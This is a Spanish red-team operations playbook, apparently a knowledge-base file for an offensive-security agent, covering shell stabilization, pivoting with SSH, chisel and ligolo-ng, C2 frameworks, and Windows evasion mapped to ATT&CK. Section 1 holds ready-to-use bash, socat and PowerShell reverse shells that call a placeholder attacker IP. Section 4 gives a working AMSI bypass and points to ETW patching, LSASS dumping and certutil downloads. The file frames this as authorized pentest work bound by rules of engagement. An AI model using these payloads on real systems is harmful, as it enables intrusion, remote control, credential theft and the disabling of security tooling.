# RED OPS INFRA — Pivoting, túneles y evasión de detección

> Lo que separa un pentest de un Red Team real: mantener acceso, moverse por redes segmentadas y no ser detectado. Engagement real: cada acción aquí se documenta para revertir; lab: velocidad sobre sigilo.

## 1. Stabilización de shells (primera acción tras cualquier foothold)

```bash
# Linux PTY interactivo:
python3 -c 'import pty;pty.spawn("/bin/bash")'; Ctrl+Z; stty raw -echo; fg
# Shells resistentes y port-forward ad-hoc:
socat TCP-LISTEN:9001,reuseaddr,fork EXEC:'bash -li'      # en target
socat TCP:TARGET:9001 -                                   # en tu host, con readline/pty del lado local
# Reverse shell universal (payload de referencia):
bash -i >& /dev/tcp/TU_IP/4444 0>&1
# Windows sin herramientas extra:
powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient('TU_IP',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$e=[Text.Encoding]::ASCII.GetBytes($r2);$s.Write($e,0,$e.Length)}"
```

## 2. Túneles y pivoting (elijo según qué está bloqueado)

| Necesidad | Herramienta | Patrón |
|---|---|---|
| Puerto remoto → mi host | SSH local fwd | `ssh -L 3389:HOST2:3389 user@pivot` |
| Mi puerto → red interna | SSH dynamic (SOCKS) | `ssh -D 1080 user@pivot` + `proxychains` |
| Sin shell interactivo | chisel | server `-reverse`; client `r:tunnel:socks` |
| Solo HTTP sale | sshuttle / httptunnel / ICMP | tunneling creativo |
| Todo protocolo | frp / nps / WireGuard | C2 infrastructure para engagement largo |

**Regla**: mapas mentales con diagramas simples `host --puerto--> host2`. Cada túnel anotado en registro (se limpian al final).

```bash
proxychains nmap -sT -Pn ...
chisel client TU_IP:8008 R:socks       # el clásico multiuso
```
Puertos habituales que caen tras escaneo desde footholds: los "nuevos" hosts internos van a FASE 1 otra vez, en bucle.

### 2b. Multi-hop y doble pivot (A→B→C cuando cada salto es una red distinta)

Regla: cada salto añade un tunel; el tráfico acumulado se enrutará por TODOS los saltos previos. Montar por capas y verificar cada capa ANTES de la siguiente (oráculo R39: ping/curl al host del salto siguiente desde tu host).

```bash
# SALTO 1 (A→B): SSH local-forward o dynamic si B tiene sshd:
ssh -D 1080 user@B                      # SOCKS en tu host → toda la red de B
ssh -L 9001:C:22 user@B                 # forwards puntuales B→C

# SALTO 2 (B→C) sobre el mismo canal — doble pivot:
# opción 1 (ssh en B con ProxyCommand que pasa por el SOCKS local):
ssh -o ProxyCommand='nc -X 1 -x 127.0.0.1:1080 %h %p' user@C
# opción 2 (chisel server en A, client en B): en A: chisel server -p 8008 --reverse
#   en B: chisel client A:8008 R:socks   → ahora C es alcanzable vía B con proxychains
# opción 3 (ligolo-ng — TUN virtual, SIN binarios en los saltos intermedios):
#   en A (atacante): ligolo -selfproxy -i tun0        (interactivo, gestiona sesiones)
#   en B (pivot 1):  ./agent -connect A_IP:11601 -ignore-cert   # agent.exe en Windows
#   en B:            session_toggle --interactive; ifconfig   → ver la red de B
#   en B:            add 10.10.10.0/24                    → ruta a la red de C
#   en A:            ligolo> session-start <id-C>  y agent en C: ./agent -connect B_IP:11602
#   → C queda colgando de A a través de B sin instalar nada extra en B si B ya ejecuta el agent.
```

Cuándo ligolo-ng sobre chisel/ssh: (a) el pivot intermedio es Windows sin binarios ofensivos (agent.exe único, autocontenido), (b) necesitas TUN (tráfico IP completo: SMB/Kerberos/LDAP/RDP, no solo TCP-forward), (c) quieres gestión de sesiones interactiva desde un solo punto. Chisel/ssh siguen valiendo cuando el pivot ya tiene shell y nada que subir.

### 2c. Descubrimiento interno SIN binarios (cuando no hay nmap/ffuf en el pivot)

Tras cada foothold, la red vecina se descubre con lo que ya trae el SO:

```bash
# Linux:
ip r                                    # rutas: revela subredes vecinas NO visibles desde fuera
ip a                                    # interfaces: cuántas redes tiene el pivot (= pivots posibles)
cat /proc/net/tcp /proc/net/arp         # conexiones/ARP vivas: hosts reales con los que ya habló
arp -a || ip neigh                      # tabla ARP local
# Windows (sin binarios):
route print                             # rutas + gates
arp -a                                  # tabla ARP
netstat -rn                             # conexiones activas
# Barrido barato de la subred routeada (bash /dev/tcp, sin nmap):
for i in $(seq 1 30); do (echo >/dev/tcp/10.10.10.$i/22) 2>/dev/null && echo "10.10.10.$i:22 OPEN"; done
# Escáner completo SOLO desde tu host vía el túnel: proxychains nmap -sT -Pn 10.10.10.0/24
```

Orden: primero `ip r`/`ip a`/ARP (evidencia de qué redes EXISTEN), después barrido dirigido a esas subredes, y el nmap-through-tunnel solo para el detalle de puertos de los hosts que respondieron.

## 3. C2 — uso mínimo consciente

- **Frameworks comunes a conocer** por nombre y concepto: Sliver/Havoc/Covenant (implants memory-safe), Mythic (agentes intercambiables), Metasploit (exploitation framework with post modules).
- Modo operativo recomendado: **listeners por túnel propio**, no exponer infraestructura pública; malleable profiles y jitters configurables.
- En Windows, alternativas nativas sin binarios raros: WinRM (`winrs -r:HOST cmd`), WMI/eventing subscriptions, RDP con tunnelado via SSH/SOCKS.

## 4. Stealth (TA0005, ex-«Defense Evasion») + Defense Impairment (TA0112) — evasión técnica Windows (con criterio: en labs casi nunca hace falta)

- **AMSI bypass** antes de ejecutar PowerShell firmado-detectado:
```powershell
$a=[Ref].Assembly.GetType('System.Management.Automation.Amsi'+[char]90+'tils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true)
```
- **ETW patching** como complemento previo a dumping manual de LSASS (`comsvcs.dll MiniDump` o copia de proceso handle-based).
- **Herramientas LOLBAS al máximo**: `certutil.exe -urlcache -split -f`, `mshta`, `rundll32 javascript`, `bitsadmin` — reduce binarios nuevos = menos alertas.
- **Conciencia de huella**: preferir credenciales ya presentes (PTH/PTT) sobre exploits ruidosos; mantener timestamps del estilo auditado; en engagements reales el objetivo suele ser demostrar alcance SIN quebrar la operación.

## 5. Anti-forense responsable (solamente documentación segura del artefacto)
No borrar logs ni modificar evidencias salvo ROE explícito (destruir evidencia es ilegal en muchos entornos productivos) — documentar SIEMPRE qué fue tocado, cuándo, cómo revertirlo, cuál es el punto de reinstalación. Cleanup final obligatorio.

> **Ejecución de artefactos del target:** antes de ejecutar un binario bajado, un `sh -c` o un script que el propio target escribe, pasar el argv por `resources/scripts/artifact_guard.py` (señales EGRESS/OPAQUE/DESTRUCTIVO/PRIVILEGIADO/ESCAPE → LOG/APPROVE/BLOCK; `--log` deja huella en `decisions`). Disciplina del «sandbox duro» de ARTEX sin plataforma: `resources/recipes/KB-ARTG-01.md`.

## ATT&CK mapping principal
T1072 software deployment tools · T1105 ingress tool transfer · T1090 proxy · T1572 protocol tunneling · T1573 encrypted channel · T1219 remote access software · T1562 impair defenses *(solo si ROE lo autoriza)*

## 6. Evasión — taxonomía ATT&CK v20.1 (TA0005 Stealth + TA0112 Defense Impairment)
Fuente-mapa: `regression/proposals-V3/E2_COBERTURA_WSTG_ATT%CK_matriz.md` §2 (tácticas v20.1) / §4-gap#9 / §6-QW-3. En v20.1 `TA0005` pasa a **Stealth** (antes «Defense Evasion») y aparece **`TA0112` Defense Impairment**. Reencuadre (no se borra nada): el texto de §4 mapea a estas dos tácticas.
- **Stealth (TA0005):** T1027 ofuscación · T1036 masquerading · T1140 deobfuscate · T1070 indicator-removal (solo cleanup-responsable; PROHIBIDO borrado, `ops/opsec.md`) · T1218 system-binary-proxy (LOLBAS).
- **Defense Impairment (TA0112, solo si ROE):** T1562 impair-defenses (AMSI/ETW) · T1562.001 disable/modify-tools (códigos AV del host = caso AV01).
- **Puntas nuevas (carril propio):** T1620 reflective-code-loading · T1553 subvert-trust-controls · T1497 sandbox/VM-evasion · T1556 modify-auth-process.
- Diferencia crítica: **Stealth** = no llamar la atención; **Impairment** = romper el sensor — la segunda suele cruzar el límite de ROE y se declara antes de tocar nada.

## 7. Persistence & Collection (puntas mínimas — cruzar ROE)
Fuente-mapa: E2 §2 / §4-gap#8. No es carril completo aún (E2 recomienda extender `ad-network.md`; fuera-de-esta-W1): aquí solo el puntero para no cerrar la superficie.
- **Persistence:** T1136 create-account · T1098 account-manipulation · T1543 create/modify-system-process · T1547 boot/logon-autostart.
- **Collection:** T1119 automated-collection (recibir/no-tocar; staging-mínimo, exfil simulada según `ops/opsec.md`).
- Regla: toda persistencia es temporal y con plan-de-reversión documentado (R30); en lab se declara, en engagement-real espera ROE explícito.

> ATT&CK-mapping v20.1: la línea `## ATT&CK mapping principal` (arriba de este §6) se conserva íntegra; se añade aquí la taxonomía-de-carril `TA0005 Stealth` + `TA0112 Defense Impairment`.

> **Checkpoint-W1 QW-3 (2026-12-07T16:43:31+01:00):** cirugía add-only (reencuadre §4 + §6/§7); post-cambio `python regression/run_eval.py` → `RESULTADO: 17/17 checks superados` · `doctrine_lint.py` verde. stdout íntegro en `htb-lab/experiment-log.md` ACTA-2026-12-07a-W1.
